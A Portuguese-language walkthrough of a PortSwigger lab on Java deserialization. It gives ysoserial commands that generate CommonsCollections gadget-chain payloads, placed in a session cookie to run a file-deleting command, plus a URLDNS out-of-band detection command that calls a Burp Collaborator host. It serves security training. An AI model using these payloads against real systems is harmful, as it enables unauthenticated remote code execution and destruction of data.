# Lab 05 — Exploiting Java Deserialization with Apache Commons

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-java-deserialization-with-apache-commons  
**Categoria:** Insecure Deserialization

## Objetivo
Usar ysoserial com a gadget chain `CommonsCollections4` para executar código remoto e deletar `/home/carlos/morale.txt`.

## Vulnerabilidade
O cookie de sessão contém um objeto Java serializado (identificável pelo prefixo `rO0AB` em Base64). O classpath da aplicação inclui Apache Commons Collections, biblioteca com gadget chains conhecidas que permitem executar código arbitrário durante a desserialização via `readObject()`.

## Passos para resolver
1. Faça login com `wiener:peter`
2. Capture a requisição `GET /my-account` e envie para o Repeater
3. Observe o cookie de sessão começando com `rO0AB` (objeto Java em Base64)
4. Baixe o ysoserial: https://github.com/frohoff/ysoserial
5. Gere o payload com o comando adequado para a versão Java do servidor
6. Copie a saída Base64
7. No Repeater, substitua o valor do cookie pelo payload gerado
8. URL-encode o payload (Ctrl+U no Burp)
9. Envie a requisição

## Payload
Para Java 15 ou inferior:
```bash
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

Para Java 16 ou superior:
```bash
java \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
  --add-opens=java.base/java.net=ALL-UNNAMED \
  --add-opens=java.base/java.util=ALL-UNNAMED \
  -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

Outros gadget chains para tentar se CommonsCollections4 não funcionar:
```bash
# Detecção universal (URLDNS — funciona em qualquer versão Java)
java -jar ysoserial-all.jar URLDNS 'http://SEU-COLLABORATOR.burpcollaborator.net' | base64

# Alternativas
java -jar ysoserial-all.jar CommonsCollections1 'rm /home/carlos/morale.txt' | base64
java -jar ysoserial-all.jar CommonsCollections6 'rm /home/carlos/morale.txt' | base64
```

## Por que funciona
O ysoserial gera um bytestream Java serializado que, quando desserializado pelo `ObjectInputStream.readObject()`, percorre uma cadeia de objetos encadeados (gadget chain) presentes no classpath da aplicação. A cadeia `CommonsCollections4` usa classes do Apache Commons Collections para construir um grafo de objetos que culmina na execução de `Runtime.exec()` com o comando especificado. O cookie é deserializado pelo servidor antes de qualquer verificação de autenticação, tornando o ataque pré-autenticado.
